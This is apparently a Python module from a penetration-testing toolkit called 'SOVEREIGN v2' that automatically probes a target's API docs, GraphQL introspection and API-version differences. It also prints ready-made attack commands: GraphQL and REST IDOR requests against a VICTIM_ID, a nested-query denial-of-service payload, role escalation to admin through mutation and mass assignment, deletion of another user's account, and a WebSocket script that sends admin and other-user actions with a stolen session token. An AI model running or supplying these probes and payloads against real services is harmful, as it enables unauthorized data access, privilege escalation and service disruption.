"""SOVEREIGN v2 — Deep API Security Testing
IMPROVEMENTS v3:
- Response diffing between API versions (auto-runs)
- WebSocket testing with auth token support
- Auto-run key discovery checks
"""
import os, subprocess, json

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""):
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")
def OK(t): print(f"\033[92m    ✓ {t}\033[0m")
def WARN(t): print(f"\033[91m    ⚠ {t}\033[0m")

def curl_get(url, headers=None, timeout=10):
    cmd = ['curl', '-sk', '--max-time', str(timeout), url]
    if headers:
        for k, v in headers.items():
            cmd += ['-H', f'{k}: {v}']
    try:
        r = subprocess.run(cmd, capture_output=True, text=True)
        return r.stdout, r.returncode
    except:
        return "", 1

def curl_post(url, data, headers=None, timeout=10):
    cmd = ['curl', '-sk', '--max-time', str(timeout), '-X', 'POST', url]
    if headers:
        for k, v in headers.items():
            cmd += ['-H', f'{k}: {v}']
    cmd += ['-d', data]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True)
        return r.stdout, r.returncode
    except:
        return "", 1

def run(target, url, out):
    S("DEEP API SECURITY — Full Surface Coverage")

    # ── AUTO-RUN: API Discovery ───────────────────────────────────────────────
    s("API Discovery — Auto-Checking Common Endpoints (running now...)")
    discovery_endpoints = [
        "/swagger.json", "/openapi.json", "/api-docs",
        "/api/v1", "/api/v2", "/api/v3",
        "/graphql", "/api/graphql",
        "/.well-known/openapi.json",
        "/api/swagger.json", "/docs/api",
    ]

    found_endpoints = []
    for ep in discovery_endpoints:
        resp, code = curl_get(f"{url}{ep}", timeout=8)
        if resp and len(resp) > 50 and any(k in resp.lower() for k in ['path', 'swagger', 'openapi', 'query', 'schema', 'api']):
            found_endpoints.append(f"{url}{ep}")
            WARN(f"API docs found: {url}{ep} ({len(resp)} bytes)")
        else:
            print(f"\033[90m    [-] {ep} — nothing useful\033[0m")

    with open(os.path.join(out, "api_discovered.txt"), 'w') as f:
        f.write('\n'.join(found_endpoints) if found_endpoints else "No API docs auto-discovered\n")
    if found_endpoints:
        OK(f"{len(found_endpoints)} endpoints → api_discovered.txt")
    else:
        OK("No open API docs found")

    # ── AUTO-RUN: GraphQL Introspection ───────────────────────────────────────
    s("GraphQL — Auto Introspection Test (running now...)")
    gql_endpoints = ["/graphql", "/api/graphql", "/graphql/v1", "/seller-api/graphql"]
    gql_payload = '{"query":"{__schema{types{name}}}"}'

    for ep in gql_endpoints:
        resp, _ = curl_post(f"{url}{ep}", gql_payload, {"Content-Type": "application/json"})
        if resp and "__schema" in resp:
            WARN(f"GraphQL introspection ENABLED: {url}{ep}")
            with open(os.path.join(out, "graphql_schema.txt"), 'w') as f:
                f.write(resp)
            OK("Full schema → graphql_schema.txt")
        elif resp and "errors" in resp.lower():
            print(f"\033[90m    [-] {ep} — errors (likely protected)\033[0m")
        elif resp and "not found" not in resp.lower() and len(resp) > 20:
            WARN(f"Interesting response at {ep}: {resp[:100]}")

    # ── Manual GraphQL commands ───────────────────────────────────────────────
    s("GraphQL — Manual Attack Commands (need auth token)")
    I("Replace TOKEN and VICTIM_ID with real values")
    gql_attacks = [
        (f"curl -s -X POST '{url}/graphql' -H 'Content-Type: application/json' -H 'Authorization: Bearer TOKEN' -d '{{\"query\":\"{{user(id:VICTIM_ID){{email,profile,orders{{}}}}}}}}'", "IDOR via GraphQL"),
        (f"curl -s -X POST '{url}/graphql' -H 'Content-Type: application/json' -d '{{\"query\":\"{{users{{orders{{items{{product{{reviews{{author{{orders{{items{{product{{name}}}}}}}}}}}}}}}}}}}}}}'", "Nested query DoS"),
        (f"curl -s -X POST '{url}/graphql' -H 'Content-Type: application/json' -H 'Authorization: Bearer REGULAR_TOKEN' -d '{{\"mutation\":\"{{updateUser(id:1,role:\\\"admin\\\"){{id,role}}}}}}'", "Mutation privilege escalation"),
    ]
    for cmd, desc in gql_attacks:
        C(cmd, desc)

    # ── AUTO-RUN: Response Diffing ────────────────────────────────────────────
    s("API Version Downgrade — AUTO Response Diffing (running now...)")
    I("Comparing v1 vs v2 responses to detect auth differences")

    diff_pairs = [
        ("/api/v1/users", "/api/v2/users"),
        ("/api/v1/user/profile", "/api/v2/user/profile"),
        ("/api/v1/admin/users", "/api/v2/admin/users"),
        ("/api/v1/products", "/api/v2/products"),
        ("/api/v1/orders", "/api/v2/orders"),
    ]

    diff_results = []
    for ep1, ep2 in diff_pairs:
        r1, _ = curl_get(f"{url}{ep1}", timeout=8)
        r2, _ = curl_get(f"{url}{ep2}", timeout=8)

        if not r1 and not r2:
            continue

        # Compare status codes via headers
        r1_code = subprocess.run(
            ['curl', '-sk', '-o', '/dev/null', '-w', '%{http_code}', f"{url}{ep1}"],
            capture_output=True, text=True
        ).stdout.strip()
        r2_code = subprocess.run(
            ['curl', '-sk', '-o', '/dev/null', '-w', '%{http_code}', f"{url}{ep2}"],
            capture_output=True, text=True
        ).stdout.strip()

        if r1_code != r2_code:
            finding = f"VERSION DIFF: {ep1}={r1_code} vs {ep2}={r2_code}"
            diff_results.append(finding)
            WARN(finding)
        elif r1 and r2 and len(r1) != len(r2):
            finding = f"SIZE DIFF: {ep1}({len(r1)}b) vs {ep2}({len(r2)}b) — different data exposed!"
            diff_results.append(finding)
            WARN(finding)
        else:
            print(f"\033[90m    [-] {ep1} vs {ep2} — same response\033[0m")

    with open(os.path.join(out, "api_version_diff.txt"), 'w') as f:
        f.write('\n'.join(diff_results) if diff_results else "No version differences detected\n")
    if diff_results:
        OK(f"{len(diff_results)} differences → api_version_diff.txt")
    else:
        OK("No version auth differences found")

    # ── Manual REST API commands ──────────────────────────────────────────────
    s("REST API — Manual Auth & IDOR Testing (need real tokens)")
    I("Replace TOKEN, USER2_TOKEN, VICTIM_ID with real values from Burp")
    rest_tests = [
        (f"curl -s '{url}/api/v1/users' -H 'Authorization: Bearer TOKEN' | jq .", "Excessive data exposure check"),
        (f"curl -s '{url}/api/v1/users/VICTIM_ID' -H 'Authorization: Bearer YOUR_TOKEN'", "IDOR — access another user"),
        (f"curl -s -X DELETE '{url}/api/v1/users/VICTIM_ID' -H 'Authorization: Bearer USER_TOKEN'", "BFLA — delete as regular user"),
        (f"curl -s -X PATCH '{url}/api/v1/users/YOUR_ID' -H 'Content-Type: application/json' -H 'Authorization: Bearer TOKEN' -d '{{\"role\":\"admin\"}}'", "Mass assignment — role escalation"),
        (f"curl -s '{url}/api/v1/admin/users' -H 'Authorization: Bearer REGULAR_TOKEN'", "BFLA — admin endpoint with user token"),
        (f"for method in GET POST PUT PATCH DELETE OPTIONS; do echo -n \"$method: \"; curl -s -X $method '{url}/api/v1/users/1' -H 'Authorization: Bearer TOKEN' -o /dev/null -w '%{{http_code}}'; echo; done", "HTTP method testing"),
    ]
    for cmd, desc in rest_tests:
        C(cmd, desc)

    # ── WebSocket Testing with Auth Support ───────────────────────────────────
    s("WebSocket Security Testing (with auth token support)")
    I("Set AUTH_TOKEN to your session token from browser devtools/Burp")
    ws_script = f"""python3 << 'PYEOF'
import asyncio, json, sys

# ── CONFIGURE THESE ──────────────────────────────────────────
AUTH_TOKEN = ""          # Paste your Bearer token here
SESSION_COOKIE = ""      # Or paste session cookie here
TARGET_WS = "{url.replace('https://','wss://').replace('http://','ws://')}/ws"
# ─────────────────────────────────────────────────────────────

try:
    import websockets
except ImportError:
    print("Run: pip install websockets")
    sys.exit(1)

async def test_ws():
    headers = {{}}
    if AUTH_TOKEN:
        headers["Authorization"] = f"Bearer {{AUTH_TOKEN}}"
    if SESSION_COOKIE:
        headers["Cookie"] = SESSION_COOKIE

    print(f"[*] Testing WebSocket: {{TARGET_WS}}")
    if not AUTH_TOKEN and not SESSION_COOKIE:
        print("[!] Warning: No auth token set — tests may fail")

    tests = [
        {{"type":"admin","action":"list_users"}},
        {{"type":"subscribe","channel":"user_1_updates"}},
        {{"type":"message","to_user_id":1,"content":"test"}},
        {{"type":"bid","auction_id":1,"amount":0.01}},
    ]

    try:
        async with websockets.connect(TARGET_WS, extra_headers=headers) as ws:
            for test in tests:
                try:
                    await ws.send(json.dumps(test))
                    resp = await asyncio.wait_for(ws.recv(), timeout=5)
                    print(f"[+] Sent: {{test}}")
                    print(f"    Got:  {{resp[:200]}}")
                except asyncio.TimeoutError:
                    print(f"[-] No response for: {{test}}")
                except Exception as e:
                    print(f"[!] Error: {{e}}")
    except Exception as e:
        print(f"[!] Connection failed: {{e}}")
        print(f"    Try different WebSocket endpoints:")
        for ep in ['/ws', '/socket', '/cable', '/live', '/stream']:
            print(f"    wss://{target}{ep}")

asyncio.run(test_ws())
PYEOF"""
    C(ws_script, "WebSocket tester (set AUTH_TOKEN first)")

    print(f"\n\033[92m[✓] API analysis complete\033[0m")
    print(f"\033[96m[*] api_discovered.txt | api_version_diff.txt | graphql_schema.txt\033[0m")
